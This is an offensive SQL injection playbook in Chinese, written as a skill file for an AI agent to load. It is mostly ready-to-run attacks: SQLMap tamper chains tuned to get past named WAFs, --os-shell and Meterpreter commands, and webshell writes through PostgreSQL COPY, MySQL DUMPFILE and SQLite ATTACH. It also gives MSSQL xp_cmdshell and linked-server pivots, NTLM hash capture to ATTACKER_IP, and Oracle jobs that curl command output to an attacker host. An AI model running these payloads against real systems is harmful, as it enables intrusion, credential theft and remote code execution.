# SQLMap 高级工作流与深度 SQL 注入技术

> **AI LOAD INSTRUCTION**: 当你需要 SQLMap tamper 链配方、INSERT/UPDATE/DELETE 注入模式、GraphQL+SQLi、WAF 绕过 tamper 叠加，或基础模型容易遗漏的特定数据库高级函数时加载本文件。假定主 [SKILL.md](./SKILL.md) 已加载以了解基础。

---

## 1. SQLMAP — 高级工作流

### 1.1 Tamper 脚本矩阵

Tamper 脚本会修改 payload 以规避 WAF/IDS。可用逗号叠加多个。

| Tamper | 效果 | 目标 |
|---|---|---|
| `space2comment` | `SELECT/**/username` | 拦截字面空格的 WAF |
| `space2plus` | `SELECT+username` | URL 编码空格过滤器 |
| `space2hash` | `SELECT%23%0ausername` | MySQL — `#\n` 作为空格 |
| `space2mssqlblank` | 用随机空白字符（`%00`–`%0F`）替换空格 | MSSQL |
| `space2morehash` | 更激进的 `#\n` 填充 | 严格 WAF 后的 MySQL |
| `between` | 用 `NOT BETWEEN 0 AND` 代替 `>` | 拦截比较运算符的 WAF |
| `charencode` | 对所有字符做 URL 编码 | 通用规避 |
| `chardoubleencode` | 双重 URL 编码 | 在 WAF 前解码一次的代理 |
| `randomcase` | `SeLeCt` | 区分大小写的 WAF 规则 |
| `randomcomments` | `SEL/**/ECT` | 基于特征码的 WAF |
| `equaltolike` | `=` → `LIKE` | 拦截 `=` 的 WAF |
| `greatest` | `>` → `GREATEST(val,X)=val` | 拦截运算符的 WAF |
| `ifnull2ifisnull` | `IFNULL` → `IF(ISNULL(...))` | MySQL 特定 WAF |
| `modsecurityversioned` | `/*!50000SELECT*/` | MySQL 上的 ModSecurity CRS |
| `modsecurityzeroversioned` | `/*!00000SELECT*/` | 版本匹配宽松的 ModSecurity |
| `unionalltounion` | `UNION ALL SELECT` → `UNION SELECT` | 针对 `UNION ALL` 的规则 |
| `percentage` | 在字符间插入 `%`：`S%E%L%E%C%T` | IIS/ASP classic |
| `appendnullbyte` | 追加 `%00` | 语言级空字节截断 |
| `halfversionedmorekeywords` | `/*!0SELECT*/` | MySQL 版本注释技巧 |
| `base64encode` | 对整个 payload 做 Base64 编码 | 自定义解码器 |
| `symboliclogical` | `AND` → `&&`, `OR` → `||` | 基于关键字的 WAF |
| `versionedkeywords` | `/*!SELECT*/` | MySQL 版本注释 |
| `versionedmorekeywords` | 更多关键字包裹在 `/*!*/` 中 | MySQL 扩展 |
| `bluecoat` | 将 SQL 关键字后的空格替换为 `%09` | Blue Coat ProxySG |
| `sp_password` | 在末尾追加 `--sp_password` | MSSQL 日志隐藏 |

### 1.2 WAF 绕过 Tamper 链配方

```bash
# MySQL behind ModSecurity CRS
sqlmap -u "$URL" --tamper=space2comment,between,randomcase,modsecurityversioned

# MySQL behind Cloudflare
sqlmap -u "$URL" --tamper=space2comment,charencode,randomcase,between

# MSSQL behind IIS + generic WAF
sqlmap -u "$URL" --tamper=space2mssqlblank,randomcase,charencode,sp_password

# Oracle behind enterprise WAF
sqlmap -u "$URL" --tamper=between,randomcase,charencode

# Double-proxy (decode-once WAF in front)
sqlmap -u "$URL" --tamper=chardoubleencode,space2comment,randomcase

# IIS/ASP with percentage filter
sqlmap -u "$URL" --tamper=percentage,space2comment,randomcase

# PostgreSQL behind strict keyword WAF
sqlmap -u "$URL" --tamper=space2comment,between,randomcase,symboliclogical
```

### 1.3 --technique 标志

控制 SQLMap 尝试哪些注入技术：

| 标志 | 技术 | 何时使用 |
|---|---|---|
| `B` | 布尔盲注 | 默认首试；条件响应差异 |
| `E` | 报错注入 | 响应中有可见 SQL 报错 |
| `U` | 基于 UNION 查询 | 内联数据提取，最快 |
| `S` | 堆叠查询 | 多语句支持（MSSQL、PostgreSQL） |
| `T` | 时间盲注 | 无可见差异；最后手段 |
| `Q` | 内联查询 | 另一语句内的子查询 |

```bash
# Only try UNION and error-based (fast, less noise):
sqlmap -u "$URL" --technique=UE

# Stacked queries for MSSQL xp_cmdshell:
sqlmap -u "$URL" --technique=S --os-shell

# Blind-only (stealthy recon):
sqlmap -u "$URL" --technique=BT
```

### 1.4 --risk 与 --level 组合

| Level (1–5) | 效果 |
|---|---|
| 1 | 默认；测试 GET/POST 参数 |
| 2 | 还测试 Cookie 值 |
| 3 | 还测试 User-Agent、Referer |
| 4 | 每个参数更多 payload |
| 5 | 所有参数、所有头、所有 payload 变体 |

| Risk (1–3) | 效果 |
|---|---|
| 1 | 默认；无害 payload |
| 2 | 增加重型时间型 payload |
| 3 | 增加基于 `OR` 的 payload（可能修改数据 — 有 UPDATE/DELETE 风险） |

```bash
# Thorough scan (headers, cookies, aggressive payloads):
sqlmap -u "$URL" --level=5 --risk=3

# Stealthy initial recon:
sqlmap -u "$URL" --level=2 --risk=1

# Cookie injection focus:
sqlmap -u "$URL" --level=2 --cookie="token=abc*" --risk=2
```

### 1.5 二阶注入（--second-url）

```bash
# Inject into registration form, observe result on profile page:
sqlmap -u "https://target.com/register" \
  --data="username=test*&password=pass" \
  --second-url="https://target.com/profile" \
  --second-req="second_request.txt"

# --second-url: URL where injected payload manifests
# --second-req: full request file for the second URL (optional)
```

### 1.6 操作系统级利用

```bash
# Interactive OS shell (requires stacked queries + priv):
sqlmap -u "$URL" --os-shell
# Tries: xp_cmdshell (MSSQL), UDF (MySQL), PL/Python (PostgreSQL)

# Meterpreter session:
sqlmap -u "$URL" --os-pwn
# Uploads stager, connects to Metasploit handler

# Read server files:
sqlmap -u "$URL" --file-read="/etc/passwd"

# Write webshell:
sqlmap -u "$URL" --file-write="shell.php" --file-dest="/var/www/html/shell.php"

# Specific DBMS for UDF path:
sqlmap -u "$URL" --os-shell --dbms=mysql
```

### 1.7 常用标志参考

```bash
# Force DBMS to skip fingerprinting:
--dbms=mysql|mssql|oracle|pgsql|sqlite

# Proxy through Burp:
--proxy="http://127.0.0.1:8080"

# Custom injection marker:
--data="id=1*"  # * marks the injection point

# JSON body:
sqlmap -u "$URL" --data='{"id":"1*"}' --content-type="application/json"

# WAF detection & identify:
--identify-waf

# Skip URL encoding (for raw-socket evasion):
--skip-urlencode

# Specify prefix/suffix for custom contexts:
--prefix="')" --suffix="-- -"

# Verbose output for debugging tamper chains:
-v 3

# Dump with specific charset (faster brute-force):
--charset="0123456789abcdef"

# Threads for faster blind extraction:
--threads=8

# Flush session to re-test:
--flush-session
```

---

## 2. INSERT / UPDATE / DELETE 注入模式

### 2.1 INSERT 语句注入

注入的值落入 `VALUES(...)` 子句内部。

```sql
-- Original:
INSERT INTO logs (user, action) VALUES ('INPUT', 'login');

-- Injected INPUT: test','login'); SELECT SLEEP(5);--
-- Result (stacked query proves arbitrary statement execution, harmless time-based PoC):
INSERT INTO logs (user, action) VALUES ('test','login'); SELECT SLEEP(5);--', 'login');
```

**通过 INSERT 外带数据**（当你能看到插入的行时）：

```sql
-- MySQL: inject subquery into visible column
INPUT: test',(SELECT password FROM users LIMIT 1))-- -
-- Result:
INSERT INTO logs (user, action) VALUES ('test',(SELECT password FROM users LIMIT 1))-- -', 'login');

-- Oracle: requires FROM dual in subquery
INPUT: test'||(SELECT username FROM all_users WHERE ROWNUM=1)||'
```

**盲注 INSERT 外带**（无法看到该行）：

```sql
-- Time-based: inject IF into a column
INPUT: test' AND IF((SELECT SUBSTRING(password,1,1) FROM users LIMIT 1)='a', SLEEP(5), 0) AND '1'='1
```

### 2.2 UPDATE 语句注入

```sql
-- Original:
UPDATE users SET email='INPUT' WHERE id=1;

-- Overwrite another column:
INPUT: attacker@evil.com', is_admin='1
-- Result:
UPDATE users SET email='attacker@evil.com', is_admin='1' WHERE id=1;

-- Overwrite WHERE clause (escalate to all rows):
INPUT: anything' WHERE 1=1;--
-- Result:
UPDATE users SET email='anything' WHERE 1=1;--' WHERE id=1;
```

**UPDATE 中的子查询数据提取**：

```sql
-- Extract data into a column you can read:
INPUT: '||(SELECT password FROM users WHERE username='admin')||'
-- Result (PostgreSQL):
UPDATE profile SET bio=''||(SELECT password FROM users WHERE username='admin')||'' WHERE id=1;
-- bio now contains admin's password hash
```

### 2.3 DELETE 语句注入

```sql
-- Application's own statement (the injectable sink):
DELETE FROM sessions WHERE token='INPUT';

-- Non-destructive proof — time-based blind extraction inside the DELETE context
-- (confirms injection WITHOUT removing rows):
INPUT: ' OR IF((SELECT SUBSTRING(password,1,1) FROM users LIMIT 1)='a', SLEEP(5), 0) OR '
-- Note: a boolean payload (e.g. ' OR '1'='1) would widen the WHERE to every row and is
-- destructive — never run it against real data; use the time-based proof above instead.
```

### 2.4 用于 INSERT/UPDATE/DELETE 的 SQLMap

```bash
# SQLMap can test non-SELECT statements with stacked queries:
sqlmap -u "$URL" --data="email=test@test.com" --technique=BST --risk=3 --level=3

# --risk=3 is needed: enables OR-based payloads used in UPDATE/DELETE contexts
# Use --string or --not-string to identify success/failure responses
```

---

## 3. GRAPHQL + SQL 注入

### 3.1 批量查询注入

GraphQL 支持在单个 HTTP 请求中批量查询 — 每个查询可能命中不同 resolver，后端使用不同 SQL 引擎：

```json
[
  {"query": "{ user(id: \"1 OR 1=1--\") { name email } }"},
  {"query": "{ product(id: \"1 UNION SELECT username,password FROM users--\") { title } }"}
]
```

### 3.2 嵌套字段注入

GraphQL resolver 常根据嵌套字段参数构造 SQL：

```graphql
{
  users(where: {name: "admin' OR '1'='1"}) {
    id
    email
    posts(orderBy: "created_at;SELECT SLEEP(5)--") {
      title
    }
  }
}
```

**参数级注入点**：

```graphql
# filter / where argument
{ users(filter: {email_contains: "' OR 1=1--"}) { id } }

# orderBy / sortBy
{ users(orderBy: "name ASC; WAITFOR DELAY '0:0:5'--") { id } }

# limit / offset
{ users(limit: "1 UNION SELECT username,password FROM admins--") { id } }

# search / full-text
{ search(query: "test' AND 1=CONVERT(int,(SELECT TOP 1 password FROM users))--") { id } }
```

### 3.3 Mutation 注入

Mutation 映射到 INSERT/UPDATE/DELETE — 测试所有输入字段：

```graphql
mutation {
  createUser(input: {
    name: "test',(SELECT password FROM users LIMIT 1))-- -"
    email: "a@b.com"
  }) {
    id
  }
}
```

### 3.4 内省 + SQLi 侦察

使用 introspection 枚举所有可能流入 SQL 的参数：

```graphql
{
  __schema {
    types {
      name
      fields {
        name
        args { name type { name } }
      }
    }
  }
}
```

寻找名为以下名称的 args：`id`、`filter`、`where`、`search`、`orderBy`、`sort`、`limit`、`offset` — 它们通常映射到 SQL 子句。

### 3.5 结合 GraphQL 使用 SQLMap

```bash
# Inline parameter marking:
sqlmap -u "https://target.com/graphql" \
  --data='{"query":"{ user(id: \"1*\") { name } }"}' \
  --content-type="application/json" \
  --technique=BEUST \
  --tamper=space2comment

# Via saved request file (recommended for complex queries):
sqlmap -r graphql_request.txt -p "id" --dbms=postgresql
```

---

## 4. 数据库特定高级函数

### 4.1 PostgreSQL — 美元符引用

使用 `$$` 分隔符完全绕过引号过滤器：

```sql
-- Standard quoting (blocked by WAF):
SELECT 'admin'

-- Dollar-sign quoting (same result, no single quotes):
SELECT $$admin$$

-- Tagged dollar quoting:
SELECT $tag$admin$tag$

-- In injection context:
' UNION SELECT $$test$$,version()--

-- Dynamic SQL execution without quotes:
SELECT $$ALTER USER postgres PASSWORD 'newpass'$$::text;
```

**用于文件 I/O 的 PostgreSQL COPY 命令**：

```sql
-- Read file:
CREATE TEMP TABLE tmp(content text);
COPY tmp FROM $$/etc/passwd$$;
SELECT * FROM tmp;

-- Write file (webshell):
COPY (SELECT $$<?php system($_GET['c']); ?>$$) TO $$/var/www/html/shell.php$$;
```

**用于二进制 I/O 的 PostgreSQL 大对象**：

```sql
SELECT lo_import($$/etc/passwd$$, 1337);
SELECT lo_get(1337);
```

**PL/pgSQL 命令执行**（如果 CREATE LANGUAGE 可用）：

```sql
CREATE OR REPLACE FUNCTION cmd(text) RETURNS text AS $$
BEGIN
  RETURN (SELECT cmd_output FROM sys_exec($1));
END;
$$ LANGUAGE plpgsql;
```

### 4.2 MSSQL — 链接服务器

链接服务器允许通过 SQL Server 信任关系进行横向移动：

```sql
-- Enumerate linked servers:
SELECT * FROM master..sysservers;
EXEC sp_linkedservers;

-- Query a linked server:
SELECT * FROM OPENQUERY(LINKED_SRV, 'SELECT @@version');

-- Execute on linked server:
EXEC ('xp_cmdshell ''whoami''') AT [LINKED_SRV];

-- Nested (double-hop) through two linked servers:
EXEC ('EXEC (''xp_cmdshell ''''whoami'''''') AT [LINKED_SRV_2]') AT [LINKED_SRV_1];
```

**MSSQL 凭据收集**：

```sql
-- Capture NTLM hash via UNC path:
EXEC master..xp_dirtree '\\ATTACKER_IP\share';

-- xp_subdirs alternative:
EXEC master..xp_subdirs '\\ATTACKER_IP\share';

-- Run Responder/Inveigh on attacker to capture NTLMv2 hash
```

**用于完整 .NET 执行的 MSSQL CLR 程序集**：

```sql
-- Requires sysadmin or ALTER ASSEMBLY permission
CREATE ASSEMBLY malicious FROM 0x4D5A... WITH PERMISSION_SET = UNSAFE;
CREATE PROCEDURE [dbo].[cmd_exec] @cmd NVARCHAR(4000) AS EXTERNAL NAME [malicious].[StoredProcedures].[cmd_exec];
EXEC cmd_exec 'whoami';
```

**MSSQL Agent Jobs**（备用命令执行路径）：

```sql
USE msdb;
EXEC dbo.sp_add_job @job_name = 'pwn';
EXEC sp_add_jobstep @job_name='pwn', @step_name='run',
  @subsystem='CmdExec', @command='whoami > C:\out.txt';
EXEC sp_add_jobserver @job_name='pwn';
EXEC sp_start_job @job_name='pwn';
```

### 4.3 Oracle — DBMS_PIPE 与高级包

```sql
-- Time-based blind via DBMS_PIPE.RECEIVE_MESSAGE:
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a', 5)--
-- Waits 5 seconds; works where SLEEP() doesn't exist

-- DBMS_LOCK.SLEEP (if DBMS_PIPE is blocked):
' AND 1=DBMS_LOCK.SLEEP(5)--

-- Heavy query time-based (no special priv):
' AND 1=(SELECT COUNT(*) FROM all_objects a, all_objects b)--
```

**用于执行操作系统命令的 Oracle DBMS_SCHEDULER**：

```sql
BEGIN
  DBMS_SCHEDULER.CREATE_JOB(
    job_name   => 'pwn',
    job_type   => 'EXECUTABLE',
    job_action => '/bin/bash',
    number_of_arguments => 2,
    enabled    => FALSE
  );
  DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('pwn', 1, '-c');
  DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('pwn', 2, 'curl http://ATTACKER/$(whoami)');
  DBMS_SCHEDULER.ENABLE('pwn');
END;
```

**通过 XMLTYPE 的 Oracle XXE**（带外外带）：

```sql
SELECT XMLTYPE('<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://ATTACKER/'||(SELECT user FROM dual)||'">]><foo>&xxe;</foo>') FROM dual;
```

**通过 Java 执行操作系统命令的 Oracle DBMS_JAVA**：

```sql
SELECT DBMS_JAVA.RUNJAVA('oracle/aurora/util/Wrapper /bin/bash -c "curl http://ATTACKER/$(id)"') FROM dual;
```

### 4.4 MySQL — 高级技巧

```sql
-- Handler command (bypass SELECT keyword filters):
HANDLER users OPEN;
HANDLER users READ FIRST;
HANDLER users CLOSE;

-- Prepared statement via hex (bypass keyword filters):
SET @q=0x53454C454354202A2046524F4D207573657273; -- SELECT * FROM users
PREPARE stmt FROM @q;
EXECUTE stmt;

-- mysql.innodb_table_stats (bypass information_schema filters):
SELECT database_name, table_name FROM mysql.innodb_table_stats;

-- sys schema (MySQL 5.7+, bypass information_schema filters):
SELECT table_name FROM sys.schema_table_statistics WHERE table_schema=database();
SELECT table_name FROM sys.x$schema_table_statistics;

-- Dumpfile (binary-safe single-row write):
SELECT 0x3C3F706870... INTO DUMPFILE '/var/www/html/shell.php';
```

### 4.5 SQLite — 高级技术

```sql
-- Attach database to write webshell:
ATTACH DATABASE '/var/www/html/shell.php' AS pwn;
CREATE TABLE pwn.cmd (txt text);
INSERT INTO pwn.cmd VALUES ('<?php system($_GET["c"]); ?>');

-- Read arbitrary file (load_extension if enabled):
-- Requires: SQLITE_ENABLE_LOAD_EXTENSION
SELECT load_extension('/path/to/malicious.so');

-- GLOB-based blind (alternative to LIKE):
SELECT * FROM users WHERE password GLOB 'a*';
```

---

## 5. WAF 绕过 — 高级 Tamper 链模式

### 5.1 ModSecurity CRS v3 绕过配方

```sql
-- Paranoia Level 1 (default):
/*!50000SELECT*/ /*!50000username*/ /*!50000FROM*/ /*!50000users*/

-- Paranoia Level 2:
%53%45%4C%45%43%54/**/username/**/FROM/**/users

-- Combine tampers:
-- sqlmap --tamper=modsecurityversioned,space2comment,randomcase,between
```

### 5.2 Cloudflare 绕过模式

```sql
-- Inline comment with version:
/*!50000UniOn*/ /*!50000SeLeCt*/ 1,2,3

-- Newline injection:
%0aSELECT%0a*%0aFROM%0ausers

-- Tabulation:
%09UNION%09SELECT%09*%09FROM%09users
```

### 5.3 AWS WAF 绕过

```sql
-- JSON-based SQLi (if Content-Type: application/json):
{"id": "1 AND 1=1"}

-- Chunked transfer encoding can split payloads across chunks
-- Some WAFs don't reassemble before inspection
```

### 5.4 多层编码

```sql
-- Double URL encode (proxy decodes once, app decodes again):
%2527 → %27 → '

-- Unicode normalization attacks:
ʼ (U+02BC) → ' in some normalizers
＇(U+FF07) → ' in some normalizers

-- Mixed encoding:
%53ELECT → SELECT (partial encoding)
```

---

## 6. 速查表 — SQLMAP 命令组合

```bash
# Full auto with WAF evasion, blind detection, and OS shell:
sqlmap -u "$URL" -p "id" --dbms=mysql --level=5 --risk=3 \
  --tamper=space2comment,between,randomcase \
  --technique=BEUST --threads=8 --os-shell

# POST JSON API with custom headers:
sqlmap -u "$URL" --data='{"user_id":"1*"}' \
  --content-type="application/json" \
  -H "Authorization: Bearer TOKEN" \
  --tamper=charencode --technique=BT

# Cookie-based injection:
sqlmap -u "$URL" --cookie="id=1*" --level=2 --risk=2

# Second-order:
sqlmap -r register.txt --second-url="https://target.com/profile"

# Read password hashes:
sqlmap -u "$URL" -p "id" --passwords --threads=8

# Dump specific table:
sqlmap -u "$URL" -D dbname -T users -C username,password --dump

# Enumerate privileges:
sqlmap -u "$URL" --privileges --roles
```
